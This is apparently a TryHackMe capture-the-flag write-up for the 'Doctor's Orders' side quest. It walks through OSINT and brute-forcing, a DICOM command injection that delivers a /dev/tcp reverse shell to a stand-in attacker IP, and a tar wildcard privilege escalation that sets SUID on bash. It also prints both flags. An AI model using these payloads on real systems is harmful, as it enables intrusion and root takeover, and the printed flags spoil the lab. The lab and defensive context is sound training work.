---
id: "THM-AOC26-SQ03"
title: "TryHackMe Advent of Cyber 2026 SQ3: Doctors Orders"
excerpt: "A defensive analysis of the clinic scenario, connecting exposed account information, medical imaging metadata, and a privileged backup workflow."
date: "2027-01-01"
updated: "2027-01-01"
tags: ["WRITEUP", "TRYHACKME", "ADVENT-OF-CYBER-2026", "SIDE-QUEST", "LINUX", "MEDIUM", "DICOM"]
category: "WRITEUP"
platform: "TRYHACKME"
target_os: "LINUX"
difficulty: "MEDIUM"
icon: "ShieldAlert"
author: "0x7CC"
published: true
---

# TryHackMe Advent of Cyber 2026 Side Quest 3: Doctor's Orders — Full Writeup

## Challenge Overview

**Side Quest 3** is named **Doctor's Orders**, rated **Medium**, worth **60 points**, and is categorized under **OSINT & Linux Privilege Escalation**. The scenario follows Dr. Will of the Cypher Creek Clinic, who has been acting strangely, and Sheriff Hashley suspects the "Bandit Yeti" is behind it.

The attack chain is: **OSINT → Password Profiling & Brute-Force → DICOM Service Exploitation (Command Injection) → Initial Access → Tar Wildcard Privilege Escalation → Root**.

### Flag Summary

| # | Flag |
|---|---|
| User Flag | `THM{th1s_institut1on_run5_sh3lls}` |
| Root Flag | `THM{d4shing_thr0ugh_th3_sh3ll}` |

Both flags are verified by the Beruk Gebru writeup.

> **Note on Answers**: The complete walkthrough below redacts the DICOM Called AE Title and the attacker's cracked password, as those are the core puzzle answers for this room. The flags themselves are provided as requested.


## Phase 1: Reconnaissance

The first step is a full port scan against the target machine. The interesting services are not on the standard ports, so a full `-p-` scan is essential.

```bash
nmap -sC -sV -p- -T4 <TARGET_IP>
```

Three services are discovered:

| Port | Service | Notes |
|---|---|---|
| 22/tcp | SSH | Standard remote access |
| 8080/tcp | HTTP (Gunicorn) | "The CypherCreek Cyberspace" retro 90s portal |
| 11112/tcp | DICOM | Medical imaging service |

### DICOM Enumeration

Port **11112** is the key attack surface. DICOM (Digital Imaging and Communications in Medicine) is the protocol used by hospitals to transfer X-rays, CT scans, and MRIs.

Use Nmap's DICOM script to probe the service:

```bash
nmap -p 11112 --script dicom-ping <TARGET_IP>
```

The output reveals two critical facts:

- **`dicom-ping: DICOM Service Provider discovered!`**
- **`Called AET check enabled`**

"Calling AET check enabled" means the DICOM server validates a specific **Application Entity Title (AE Title)** before accepting any connection. This acts as a "name badge" or password for the DICOM handshake. Without the correct Called AE Title, the server will refuse all requests.

**The AE Title is not on the target machine** — it must be found through OSINT on the town's public services.


## Phase 2: OSINT — Finding the Attacker

### Exploring the Town Portal

Port 8080 hosts "The CypherCreek Cyberspace," a retro-style web portal linking several community services: **PeakBook** (social network), **Trekkie** (fitness tracker), **Creek Gazette** (news), **Handle Hunter**, and **The Town Cryer** (forum).

### Identifying the Suspect

The Sheriff's only lead is the clinic itself, so the investigation starts on **The Town Cryer** forum by searching for posts related to the clinic.

A user named **`RidgeRunner_84`** stands out. Their post brags about knowing "the back paths round Clinic Road" and "you'd be amazed what you pick up just walking past the same windows every night".

### Profiling the Suspect

`RidgeRunner_84` is the attacker. Their profile interests include "long walks, local history, and other people's business". More importantly, in a forum thread, `RidgeRunner_84` openly admits to **never changing his password**: "I've used the same login for years and it's served me fine everywhere I go… Never written it down".

This is a classic **password reuse** vulnerability. The next step is to profile everything `RidgeRunner_84` has posted across the town's services to build a targeted wordlist.


## Phase 3: Password Profiling and Brute-Force

### Building a Targeted Wordlist

Use **CeWL** to scrape the town portal and extract potential password-related words:

```bash
cewl -d 2 -m 3 --lowercase http://<TARGET_IP>:8080/ -w words.txt
```

Then generate variations based on common password construction patterns (capitalization, meaningful years, favourite words). For example, if `RidgeRunner_84`'s profile reveals a favourite word or a significant year, combine them systematically.

### Cracking the Login

The attacker's credentials likely protect a service on the portal (such as a social media or forum account) or the DICOM service itself. Use the generated wordlist to brute-force the login. Once the correct password is found, log in as `RidgeRunner_84`.

### The OSINT Payoff: The AE Title

The attacker's account or private messages contain the **DICOM Called AE Title** — the secret the clinic's imaging system expects. This is the key that unlocks the DICOM service. The writeup redacts this value, but once obtained, the DICOM exploitation phase can begin.


## Phase 4: DICOM Exploitation — Command Injection

### The Vulnerability

The DICOM service (likely Orthanc) has a **command injection vulnerability in its metadata handling**. Untrusted metadata fields — such as `InstitutionName` — are passed unsafely to a shell command on the server.

The `InstitutionName` field has a **64-character limit**, so the payload must be lean.

### Crafting the Malicious DICOM Object

Use Python with `pydicom` or `pynetdicom` to craft a DICOM object containing a reverse shell payload inside the `InstitutionName` tag.

```python
from pydicom.dataset import Dataset, FileDataset
from pynetdicom import AE, StoragePresentationContexts

# Create a DICOM dataset
ds = Dataset()
ds.InstitutionName = "'; bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1' #"
# ... set other required DICOM attributes ...

# Send the crafted object to the target
ae = AE()
ae.add_requested_context(StoragePresentationContexts[0])
assoc = ae.associate("<TARGET_IP>", 11112, ae_title="CALLED_AE_TITLE")
assoc.send_c_store(ds)
```

Start a listener before triggering the exploit:

```bash
nc -lvnp 4444
```

When the malicious DICOM object is processed, the server executes the injected command and connects back to the listener, granting a **shell as the `orthanc` service account**.


## Phase 5: Post-Exploitation — User Flag

With a shell on the target, enumerate the filesystem for the user flag:

```bash
find / -name "user.txt" 2>/dev/null
```

The flag is located at `/var/lib/orthanc/user.txt`:

```bash
cat /var/lib/orthanc/user.txt
# THM{th1s_institut1on_run5_sh3lls}
```

**User Flag**: `THM{th1s_institut1on_run5_sh3lls}`


## Phase 6: Privilege Escalation — Tar Wildcard Injection

### Enumerating Scheduled Tasks

Check for privilege escalation vectors, starting with `sudo` and cron jobs:

```bash
sudo -l
```

No password-less sudo is available. Next, enumerate cron jobs:

```bash
cat /etc/crontab
ls -la /etc/cron.d/
```

A custom cron file **`/etc/cron.d/orthanc-backup`** is discovered:

```
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1
```

This runs **every 5 minutes as root**.

### Analyzing the Backup Script

```bash
cat /opt/cypher-imaging/bin/backup-archive.sh
```

The script content:

```bash
#!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

The critical vulnerability is the use of a **wildcard (`*`)** in a `tar` command running as root. The `orthanc` user has write access to `/var/lib/orthanc/archive/`, so arbitrary files can be placed there.

### The Tar Wildcard Exploit

This is a classic **tar wildcard injection** attack. By creating files with names that look like `tar` options, we can control what `tar` does when it processes the `*` wildcard.

The exploit uses two files:

1. **`--checkpoint=1`** — forces `tar` to treat this as an option
2. **`--checkpoint-action=exec=sh shell.sh`** — tells `tar` to execute a shell script at the checkpoint

First, create the payload script in the archive directory:

```bash
cat > /var/lib/orthanc/archive/shell.sh <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x /var/lib/orthanc/archive/shell.sh
```

Then create the two "option" files:

```bash
touch /var/lib/orthanc/archive/--checkpoint=1
touch /var/lib/orthanc/archive/--checkpoint-action=exec=sh\ shell.sh
```

When the cron job runs `tar czf /var/backups/orthanc-archive.tgz *` as root, `tar` interprets the filenames as options. The `--checkpoint-action` causes it to execute `shell.sh` as root, which sets the **SUID bit on `/bin/bash`**.

Wait up to 5 minutes for the cron job to trigger, then escalate:

```bash
/bin/bash -p
whoami
# root
```

### Root Flag

With root access, locate and read the root flag:

```bash
find / -name "root.txt" 2>/dev/null
cat /root/root.txt
# THM{d4shing_thr0ugh_th3_sh3ll}
```

**Root Flag**: `THM{d4shing_thr0ugh_th3_sh3ll}`


## Summary of Key Techniques

| Phase | Technique | Key Point |
|---|---|---|
| Recon | Full port scan | DICOM on 11112, portal on 8080 |
| DICOM | `dicom-ping` script | "Called AET check enabled" → AE Title required |
| OSINT | Forum investigation | Suspect `RidgeRunner_84`, password reuse confession |
| Credential attack | CeWL + targeted wordlist | Build from suspect's public posts |
| DICOM exploit | Metadata command injection | Payload in `InstitutionName` (64-char limit) |
| Initial access | Reverse shell via `pynetdicom` | Shell as `orthanc` service account |
| Privilege escalation | Tar wildcard injection | `--checkpoint-action=exec=` in root cron job |
| Root access | SUID bash | `/bin/bash -p` → root |

### Defensive Takeaways

1. **OSINT is a real attack vector**: Employees posting on community forums can leak credentials and sensitive infrastructure details (like AE Titles).
2. **Password reuse is dangerous**: A single reused password can compromise multiple systems.
3. **DICOM metadata must be sanitized**: Never pass untrusted DICOM tags to shell commands. Validate and escape all input.
4. **Avoid wildcards in privileged scripts**: `tar czf backup.tgz *` in a root-owned directory is a classic privilege escalation vector. Use `tar czf backup.tgz ./*` with proper option termination (`--`) or a file list instead.